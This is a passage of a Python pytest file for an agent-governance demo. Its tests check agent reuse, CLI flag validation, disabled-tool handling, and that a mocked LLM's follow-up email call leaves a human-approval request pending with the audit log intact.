        transport=httpx.MockTransport(_build_mock_groq_handler(fake_groq_key))
    )
    try:
        run4 = await run_hackathon_demo(
            session_factory=session_factory,
            settings=test_settings,
            approve_scenario_c=False,
            use_llm=True,
            llm_http_client=mock_http_3,
            reuse_existing=True,
        )
    finally:
        await mock_http_3.aclose()

    assert run4.reuse_summary is not None
    assert run4.reuse_summary["agent_reused"] is False
    assert run4.reuse_summary["agent_id"] != str(active_id_before)
    assert run4.reuse_summary["agent_id"] != str(disabled_groq.id)
    assert run4.reuse_summary["agents_before"] == 3
    assert run4.reuse_summary["agents_after"] == 4


@pytest.mark.asyncio
async def test_seed_live_reuse_existing_rejects_reset_and_disabled_tool(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    db_file = tmp_path / "existing_live.db"
    live_settings = Settings(
        env="development",
        log_json=False,
        database_url=f"sqlite+aiosqlite:///{db_file.as_posix()}",
        admin_api_key=SecretStr("axly_adm_live_test_admin_key_0123456789abcdef"),
        api_key_hash_iterations=10_000,
        rate_limit_enabled=False,
        sandbox_dir=str(tmp_path / "sandbox"),
    )

    monkeypatch.setattr(hackathon_demo, "get_settings", lambda: live_settings)

    # 1. Combining --reset and --reuse-existing is strictly rejected
    monkeypatch.setattr(
        sys,
        "argv",
        ["hackathon_demo", "--seed-live", "--reset", "--reuse-existing", "--mode", "fallback"],
    )
    with pytest.raises(SystemExit, match="cannot be combined"):
        hackathon_demo.main()

    # 2. Uninitialized DB fails cleanly when --reuse-existing is used
    with pytest.raises(SystemExit, match="alembic upgrade head"):
        await hackathon_demo._seed_live_dashboard_demo(
            reset=False,
            reuse_existing=True,
            use_llm=False,
        )

    # 3. Initialized & pre-seeded DB succeeds without temp SQLite and leaves Scenario C PENDING
    engine = build_engine(live_settings.database_url)
    try:
        async with engine.begin() as conn:
            await conn.run_sync(Base.metadata.create_all)
        factory = build_session_factory(engine)
        await run_hackathon_demo(
            session_factory=factory,
            settings=live_settings,
            approve_scenario_c=True,
            use_llm=False,
        )

        await hackathon_demo._seed_live_dashboard_demo(
            reset=False,
            reuse_existing=True,
            use_llm=False,
        )

        async with factory() as session:
            pending_count = int(
                (
                    await session.execute(
                        select(func.count())
                        .select_from(ApprovalRequest)
                        .where(ApprovalRequest.status == "pending")
                    )
                ).scalar_one()
            )
            assert pending_count == 1

            # Disabled required tool fails safely without mutating tool status
            file_tool = (
                await session.execute(select(Tool).where(Tool.name == "file_tool"))
            ).scalar_one()
            file_tool.enabled = False
            await session.commit()

        with pytest.raises(RuntimeError, match="disabled"):
            await hackathon_demo._seed_live_dashboard_demo(
                reset=False,
                reuse_existing=True,
                use_llm=False,
            )
    finally:
        await engine.dispose()


@pytest.mark.asyncio
async def test_llm_preserves_scenario_c_approval_across_followup_denied_calls(
    test_engine: AsyncEngine,
    test_settings: Settings,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    monkeypatch.setenv("CHAPERONE_LLM_API_KEY", "gsk_fake_followup_test_00000000000000")
    monkeypatch.setenv("CHAPERONE_LLM_BASE_URL", "https://api.groq.com/openai/v1")
    monkeypatch.setenv("CHAPERONE_LLM_MODEL", "openai/gpt-oss-120b")

    step = 0

    async def followup_handler(request: httpx.Request) -> httpx.Response:
        nonlocal step
        step += 1
        if step == 1:
            calls = [
                (
                    "call_1",
                    "file_tool",
                    {
                        "action": "read",
                        "resource": "documents/invoice.txt",
                        "arguments": {"path": "documents/invoice.txt"},
                    },
                )
            ]
        elif step == 2:
            calls = [
                (
                    "call_2",
                    "email_tool",
                    {
                        "action": "send",
                        "resource": "finance@company.com",
                        "arguments": {
                            "to": "finance@company.com",
                            "subject": "Invoice Summary",
                            "body": "Invoice INV-2026-001 total amount is 45000 INR.",
                        },
                    },
                )
            ]
        elif step == 3:
            # Simulates Groq LLM trying create_draft on finance@company.com after PENDING send
            calls = [
                (
                    "call_3",
                    "email_tool",
                    {
                        "action": "create_draft",
                        "resource": "finance@company.com",
                        "arguments": {
                            "to": "finance@company.com",
                            "subject": "Invoice Summary",
                            "body": "Invoice INV-2026-001 total amount is 45000 INR.",
                        },
                    },
                )
            ]
        else:
            calls = []

        if calls:
            msg = {
                "role": "assistant",
                "content": None,
                "tool_calls": [
                    {
                        "id": cid,
                        "type": "function",
                        "function": {"name": name, "arguments": json.dumps(args)},
                    }
                    for cid, name, args in calls
                ],
            }
        else:
            msg = {"role": "assistant", "content": "Awaiting approval."}
        return httpx.Response(200, json={"choices": [{"message": msg}]})

    session_factory = build_session_factory(test_engine)
    mock_http = httpx.AsyncClient(transport=httpx.MockTransport(followup_handler))
    try:
        report = await run_hackathon_demo(
            session_factory=session_factory,
            settings=test_settings,
            approve_scenario_c=False,
            use_llm=True,
            llm_http_client=mock_http,
            reuse_existing=True,
        )
    finally:
        await mock_http.aclose()

    assert report.scenario_c_human_approval["initial_decision"] == "REQUIRE_APPROVAL"
    assert report.scenario_c_human_approval["initial_status"] == "PENDING"
    assert report.scenario_c_human_approval["final_status"] == "pending"
    assert report.audit_integrity["intact"] is True
